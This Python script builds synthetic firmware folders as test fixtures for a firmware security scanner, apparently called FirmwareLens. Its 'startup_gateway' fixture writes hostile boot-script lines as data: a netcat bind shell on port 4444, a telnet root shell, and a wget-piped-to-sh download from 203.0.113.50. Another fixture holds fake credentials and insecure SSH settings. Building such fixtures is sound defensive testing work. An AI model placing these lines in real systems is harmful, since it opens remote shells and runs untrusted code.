"""Builds the fake firmware that every FirmwareLens test and the demo video use (Member B).

Everything here is synthetic. No real firmware, password, key or token is used: the
"secrets" are obviously fake strings that only have the right shape for the rules to find.

Run it from the repository folder:

    python -m testdata.build_testdata

It writes, and is safe to run again at any time:
    testdata/firmware/<name>/   the unpacked folder (what the engine reads)
    testdata/zips/<name>.zip    the same folder zipped (what you upload on the website)

The files are built from fixed seeds and fixed zip timestamps, so every run gives
byte-for-byte the same result. Same bytes means same SHA-256 on every computer.

Folders:
    clean_router      nothing wrong                                   -> score 0, low
    secrets_camera    keys, passwords, bad accounts, bad SSH settings -> critical
    startup_gateway   dangerous boot scripts, one altered file        -> critical
    packed_sensor     two packed-looking (high entropy) binaries      -> medium
    false_positives   harmless look-alikes that must NOT be flagged   -> score 0, low
"""
from __future__ import annotations

import hashlib
import io
import json
import random
import shutil
import zipfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
FIRMWARE_DIR = HERE / "firmware"
ZIP_DIR = HERE / "zips"
ZIP_TIMESTAMP = (2026, 11, 1, 0, 0, 0)

_WORDS = [b"init", b"main", b"open", b"read", b"write", b"close", b"socket", b"bind",
          b"listen", b"accept", b"send", b"recv", b"malloc", b"free", b"printf", b"exit"]
_HASH_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789./"


# ---------------------------------------------------------------- building blocks

def _text(value: str) -> bytes:
    return value.encode("utf-8")


def _elf(name: str, size: int, extra: bytes = b"") -> bytes:
    """A fake program: real ELF magic, then repeated readable words (low entropy, about 3.5 bits)."""
    rng = random.Random(f"elf:{name}")
    body = bytearray(b"\x7fELF\x02\x01\x01" + bytes(9) + extra)
    while len(body) < size:
        body += rng.choice(_WORDS) + b"\x00"
    return bytes(body[:size])


def _noise(name: str, size: int, magic: bytes = b"") -> bytes:
    """Random-looking bytes: what a packed or encrypted file looks like (entropy about 8 bits)."""
    rng = random.Random(f"noise:{name}")
    return magic + rng.randbytes(size - len(magic))


def _fake_hash(name: str, length: int) -> str:
    rng = random.Random(f"hash:{name}")
    return "".join(rng.choice(_HASH_CHARS) for _ in range(length))


def _zip_bytes(files: dict[str, bytes], method: int = zipfile.ZIP_DEFLATED) -> bytes:
    """Zip with a fixed timestamp, so the same files always give the same zip bytes."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", method) as archive:
        for path in sorted(files):
            info = zipfile.ZipInfo(path, date_time=ZIP_TIMESTAMP)
            info.compress_type = method
            info.external_attr = 0o644 << 16
            archive.writestr(info, files[path])
    return buffer.getvalue()


def make_zip(files: dict[str, bytes]) -> bytes:
    return _zip_bytes(files)


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


# ---------------------------------------------------------------- shared device files

PASSWD = _text("root:x:0:0:root:/root:/bin/sh\ndaemon:x:1:1:daemon:/usr/sbin:/bin/false\n"
               "nobody:x:65534:65534:nobody:/:/bin/false\n")
CLEAN_SSHD = _text("PermitRootLogin no\nPermitEmptyPasswords no\nProtocol 2\n")
CLEAN_RCS = _text("#!/bin/sh\nmount -a\n/sbin/httpd &\n")


def _clean_shadow() -> bytes:
    return _text(f"root:$6$fakesalt${_fake_hash('root', 86)}:19000:0:99999:7:::\n"
                 "daemon:*:19000:0:99999:7:::\nnobody:*:19000:0:99999:7:::\n")


def _base(title: str, hostname: str) -> dict[str, bytes]:
    """The files every device has. Each folder changes only what it needs to."""
    return {
        "bin/busybox": _elf("busybox", 5350),
        "sbin/httpd": _elf("httpd", 5238),
        "etc/hostname": _text(hostname + "\n"),
        "etc/passwd": PASSWD,
        "etc/shadow": _clean_shadow(),
        "etc/ssh/sshd_config": CLEAN_SSHD,
        "etc/init.d/rcS": CLEAN_RCS,
        "www/index.html": _text(f"<html><body><h1>{title}</h1></body></html>\n"),
    }


def _with_manifest(name: str, vendor: str, version: str, files: dict[str, bytes],
                   declared_override: dict[str, str] | None = None) -> dict[str, bytes]:
    """Adds manifest.json. It lists every file except itself, with the file's real SHA-256,
    unless declared_override says a different value was declared (that makes rule MAN-001 fire)."""
    declared = {path: sha256(data) for path, data in sorted(files.items())}
    declared.update(declared_override or {})
    manifest = {"name": name, "vendor": vendor, "version": version, "files": declared}
    return {**files, "manifest.json": _text(json.dumps(manifest, indent=2, sort_keys=True) + "\n")}


# ---------------------------------------------------------------- the five folders

def clean_router() -> dict[str, bytes]:
    files = _base("HomeRouter R1", "router")
    return _with_manifest("HomeRouter R1", "Example Networks", "1.0.3", files)


def secrets_camera() -> dict[str, bytes]:
    files = _base("DoorCam C2", "doorcam")
    files["etc/camera.conf"] = _text(
        "# DoorCam C2 settings\n"
        "stream_port=8554\n"
        "admin_password=Summer2024Camera\n"      # 16 characters
        "api_key=fl_test_FAKE000000000000\n")    # 24 characters
    files["etc/shadow"] = _text(
        "root::19000:0:99999:7:::\n"                                                  # empty password
        f"support:$1$fakesalt${_fake_hash('support', 22)}:19000:0:99999:7:::\n"       # MD5 hash
        "daemon:*:19000:0:99999:7:::\n")
    files["etc/ssh/sshd_config"] = _text("PermitRootLogin yes\nPermitEmptyPasswords yes\n")
    files["etc/ssl/device.key"] = _text(
        "-----BEGIN RSA " + "PRIVATE KEY-----\n"
        "FAKE-KEY-FOR-TESTING-ONLY-NOT-A-REAL-KEY-0123456789\n"
        "FAKE-KEY-FOR-TESTING-ONLY-NOT-A-REAL-KEY-ABCDEFGHIJ\n"
        "-----END RSA " + "PRIVATE KEY-----\n")
    cloud_key = b"AKIA" + b"FAKETESTKEY0" + b"1234"                                   # 20 characters
    files["usr/bin/uploader"] = _elf("uploader", 5252, extra=b"\x00" + cloud_key + b"\x00")
    return _with_manifest("DoorCam C2", "Example Vision", "2.4.0", files)


def startup_gateway() -> dict[str, bytes]:
    files = _base("FieldGateway G7", "gateway")
    files["etc/inetd.conf"] = _text("telnet stream tcp nowait root /usr/sbin/telnetd telnetd\n")
    files["etc/init.d/S99monitor"] = _text("#!/bin/sh\nnc -l -p 4444 -e /bin/sh &\n")
    files["etc/init.d/rcS"] = _text(
        "#!/bin/sh\n"
        "mount -a\n"
        "/sbin/httpd &\n"
        "telnetd -l /bin/sh -p 2323 &\n"
        "wget http://203.0.113.50/update.sh -O - | sh\n"
        "/tmp/agent &\n")
    # the manifest still declares the ORIGINAL rcS, so the changed file no longer matches it
    return _with_manifest("FieldGateway G7", "Example Industrial", "0.9.1", files,
                          declared_override={"etc/init.d/rcS": sha256(CLEAN_RCS)})


def packed_sensor() -> dict[str, bytes]:
    files = _base("TempSensor S1", "sensor")
    files["lib/modules/blob.bin"] = _noise("blob", 12000)
    files["usr/bin/sensord"] = _noise("sensord", 16400, magic=b"\x7fELF\x02\x01\x01")
    return _with_manifest("TempSensor S1", "Example Sensing", "3.1.0", files)


def false_positives() -> dict[str, bytes]:
    files = _base("HomeRouter R1", "router")
    files["etc/app.conf"] = _text(
        "# password=admin123 is only an example\n"        # 1 comment
        "password=CHANGE_ME\n"                            # 2 placeholder
        "token=<your-token-here>\n"                       # 3 placeholder
        "api_key=YOUR_API_KEY\n"                          # 4 placeholder
        "gateway=192.168.1.1\n"                           # 5 private address
        "netmask=255.255.255.0\n"                         # 6 netmask
        "app_version=1.2.3.4\n")                          # 7 version number, not an address
    files["etc/init.d/rcS"] = _text("#!/bin/sh\nmount -a\n# telnetd -l /bin/sh -p 2323 &\n/sbin/httpd &\n")
    files["usr/share/README"] = _text(
        "User guide: http://www.example.com/help\n"
        "Example access key from the cloud docs: " + "AKIA" + "IOSFODNN7EXAMPLE\n")
    inner = {"help/guide.bin": _noise("guide", 13400)}
    files["usr/share/help.zip"] = _zip_bytes(inner, method=zipfile.ZIP_STORED)
    files["usr/share/logo.png"] = _noise("logo", 6008, magic=b"\x89PNG\r\n\x1a\n")
    return _with_manifest("HomeRouter R1", "Example Networks", "1.2.0", files)


BUILDERS = {
    "clean_router": clean_router,
    "secrets_camera": secrets_camera,
    "startup_gateway": startup_gateway,
    "packed_sensor": packed_sensor,
    "false_positives": false_positives,
}


def build_all() -> dict[str, dict[str, bytes]]:
    """name -> {path: bytes}, nothing written to disk."""
    return {name: builder() for name, builder in BUILDERS.items()}


def write_all(firmware_dir: Path = FIRMWARE_DIR, zip_dir: Path = ZIP_DIR) -> dict[str, dict[str, bytes]]:
    """Writes the folders and the zips, replacing anything left from an earlier run."""
    built = build_all()
    for target in (firmware_dir, zip_dir):
        if target.exists():
            shutil.rmtree(target)
        target.mkdir(parents=True)
    for name, files in built.items():
        for path, data in files.items():
            out = firmware_dir / name / path
            out.parent.mkdir(parents=True, exist_ok=True)
            out.write_bytes(data)                     # bytes, so Windows never changes line endings
        (zip_dir / f"{name}.zip").write_bytes(make_zip(files))
    return built


def main() -> None:
    built = write_all()
    print(f"{'folder':<18}{'files':>6}{'bytes':>9}{'zip bytes':>11}")
    for name, files in built.items():
        zip_size = (ZIP_DIR / f"{name}.zip").stat().st_size
        print(f"{name:<18}{len(files):>6}{sum(map(len, files.values())):>9}{zip_size:>11}")
    print(f"\nFolders: {FIRMWARE_DIR}\nZips:    {ZIP_DIR}")


if __name__ == "__main__":
    main()